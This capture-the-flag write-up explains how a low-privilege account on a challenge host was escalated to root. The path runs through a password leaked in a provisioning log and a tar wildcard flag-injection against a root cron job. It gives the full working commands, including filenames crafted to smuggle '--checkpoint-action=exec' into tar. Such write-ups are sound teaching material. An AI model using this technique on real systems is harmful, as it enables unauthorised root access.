---
layout: default
title: "Bhulbhulaiya — Pwn Writeup"
---

# Bhulbhulaiya — Writeup

**Category:** Pwn (Medium) · **Points:** 600
**Target:** `ssh recon@chall.netanixctf.xyz -p <port>`

## Summary

Given a low-privilege `recon` account on a "legacy jump host," the challenge
was explicitly designed around misdirection: most of the obvious-looking
leads (a `flag.txt` sitting in a user's home directory, a revoked VPN
passphrase, a fake Slack token, an "unused" legacy app secret, a root
"hidden flag") were deliberate dead ends. The real path required correlating
several small, individually unremarkable findings: a world-readable
provisioning log leaking a service account's password, that account's
write access to a directory targeted by a root-run cron job, and a
GTFOBins-style `tar` wildcard/checkpoint-action injection to get code
execution as root — adjusted once a naive version of the technique (drop a
setuid shell) turned out to be blocked by a `nosuid` mount.

## 1. Baseline recon

```
id
whoami
sudo -l
cat /etc/os-release
```

`recon` had no sudo rights at all. Broader privilege-escalation surface
checks came up empty too:

```
find / -perm -4000 -type f 2>/dev/null   # SUID — only stock system binaries
find / -perm -2000 -type f 2>/dev/null   # SGID — only stock system binaries
getcap -r / 2>/dev/null                  # no file capabilities set
```

No writable files/dirs outside the user's own home, and no interesting
listening services:

```
find / -xdev -writable -type f 2>/dev/null
find / -xdev -writable -type d 2>/dev/null
ps aux
ss -tlnp
```

## 2. Mapping the "maze": lots of staff accounts

```
cat /etc/passwd
ls -la /home/
```

showed ~11 staff home directories. A quick per-account listing surfaced a
handful of world-readable note files scattered among otherwise-empty home
dirs — each one looking like a plausible credential lead:

- `ram/flag.txt` — turned out to be a taunting decoy flag
  ("you_are_lost_in_the_maze")
- `hari/vpn.notes` — a VPN passphrase explicitly marked "(revoked)"
- `gita/todo.txt` — a Slack token explicitly marked "fake"
- `bikash/reminder.txt` — **the real lead**: a hint that root's password is
  "cat name + birth year"
- `sita/.dbcreds` — permissions `600`, unreadable by `recon`

## 3. Chasing (and ruling out) the "cat name" hint

Several more candidate locations were checked and also turned out to be
planted dead ends:

```
cat /opt/.hidden_flag          # another decoy flag ("wrong_door...")
cat /opt/legacy/deploy.sh
cat /opt/legacy/.env           # secret explicitly marked "not-used"
```

A cron.d listing revealed the jobs actually scheduled on the box:

```
cat /etc/cron.d/heartbeat      # harmless, runs /usr/bin/true as a low-priv user
cat /etc/cron.d/nightly        # disabled (commented out)
cat /etc/cron.d/reports        # ACTIVE: root, every minute, tar's a directory
cat /etc/cron.d/e2scrub_all    # stock Debian job, unrelated
```

`/etc/cron.d/reports` was the standout: it runs **every minute**, as root,
archiving the contents of `/srv/reports` with `tar`. That directory was
checked and found writable only by the `deploy` user/group — `recon` alone
couldn't write to it.

## 4. Finding a way into `deploy`

Rather than keep guessing notes, a timestamp-based sweep found every file
actually planted by the challenge setup, by filtering for files modified
in the same narrow window as the confirmed planted files:

```
find / -xdev -newermt "2027-01-01 06:00" ! -newermt "2027-01-01 07:00" -type f 2>/dev/null
```

This surfaced a provisioning log not found by earlier targeted searches:

```
cat /var/log/provision/bootstrap.log
```

which contained, in plaintext, the bootstrap password the setup process
had assigned to the `deploy` service account — exactly the account that
owns the writable `/srv/reports` directory from step 3.

```
su deploy
```

## 5. Exploiting the root cron job

As `deploy`, `/srv/reports` was confirmed writable:

```
ls -la /srv/reports
```

`deploy` itself had no sudo rights (`sudo -l` → "may not run sudo"), so the
path to root ran entirely through the `tar`-as-root cron job. `tar`
supports a `--checkpoint`/`--checkpoint-action=exec=...` option pair, and
because the cron job invokes `tar czf /var/backups/reports.tgz *` (a shell
glob, expanded **before** `tar` ever sees it as a fixed argument list),
filenames that look like these options — created inside the target
directory — get parsed by `tar` as flags rather than as files to archive.
Since the cron job runs as root, whatever the checkpoint-action invokes
also runs as root.

A first attempt tried to leverage this to drop a **setuid-root copy of
`sh`** into `/tmp` for a reusable root shell. That part of the technique
failed: `/tmp` was mounted `nosuid` (`mount | grep /tmp` confirmed this),
so the kernel silently ignored the setuid bit regardless of `chmod 4755`.

The fix was to stop trying to leave a persistent setuid binary behind, and
instead have the checkpoint-action script do its privileged work
**immediately**, while it's actually running as root — directly copying
the (root-only-readable) flag out to somewhere the unprivileged user could
read, rather than trying to create a reusable privilege-escalation
artifact:

```
cd /srv/reports
cat > shell.sh << 'EOF'
#!/bin/sh
cp /root/flag.txt /tmp/flag_out.txt
chmod 644 /tmp/flag_out.txt
EOF
chmod +x shell.sh
```

```
touch -- --checkpoint=1
touch -- "--checkpoint-action=exec=sh shell.sh"
```

(note: `--` before each filename is needed so `touch` treats the
`--checkpoint...`-prefixed names as filenames rather than its own options;
the payload script name is referenced bare/relative, with no `/`, relying
on the cron job's own `cd /srv/reports` before it runs `tar`)

Waiting for the next minute's cron tick, then checking:

```
ls -la /tmp/flag_out.txt
cat /tmp/flag_out.txt
```

returned the flag.

## Commands used (for reference, grouped by phase — not a single combined script)

**Recon:**
```
id; whoami; sudo -l
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/passwd
ls -la /home/
```

**Reading planted notes:**
```
cat /home/hari/vpn.notes
cat /home/gita/todo.txt
cat /home/bikash/reminder.txt
cat /home/ram/flag.txt
cat /opt/.hidden_flag
cat /opt/legacy/deploy.sh
cat /opt/legacy/.env
```

**Finding the real lead:**
```
cat /etc/cron.d/reports
ls -la /srv/reports
find / -xdev -newermt "2027-01-01 06:00" ! -newermt "2027-01-01 07:00" -type f 2>/dev/null
cat /var/log/provision/bootstrap.log
su deploy
```

**Exploiting the cron job:**
```
cd /srv/reports
cat > shell.sh << 'EOF'
#!/bin/sh
cp /root/flag.txt /tmp/flag_out.txt
chmod 644 /tmp/flag_out.txt
EOF
chmod +x shell.sh
touch -- --checkpoint=1
touch -- "--checkpoint-action=exec=sh shell.sh"
# wait for the next minute's cron tick
cat /tmp/flag_out.txt
```

## Flag

```
NxCTF{[REDACTED]}
```

## Root causes / lessons

1. **Secrets in provisioning/bootstrap logs.** A plaintext password was
   written to a world-readable log file during account creation, with a
   TODO comment acknowledging it needed to be purged — but never was.
2. **Group-writable directory targeted by a root cron job.** Any directory
   that a privileged scheduled task operates on (especially with shell
   globs like `*`) must not be writable by a lower-privileged account,
   directly or via group membership — `tar`, `rsync`, `zip` and several
   other common archiving tools have well-known flag-injection tricks
   reachable this way (see GTFOBins for each).
3. **`nosuid` is a real, effective mitigation — but only for one specific
   technique.** It stopped the setuid-binary approach outright, but didn't
   stop the underlying root code-execution primitive from being useful in
   a different way (acting synchronously within the privileged process
   rather than trying to persist a privileged artifact afterward).
4. **Volume of decoys as a challenge mechanic.** Several plausible-looking
   "answers" (a flag file, credentials marked revoked/fake/unused) were
   intentionally present to cost time; cross-checking claims in the notes
   themselves (explicit "(revoked)"/"fake"/"not-used" labels) and
   correlating timestamps across the filesystem were both effective ways
   to separate real leads from red herrings.
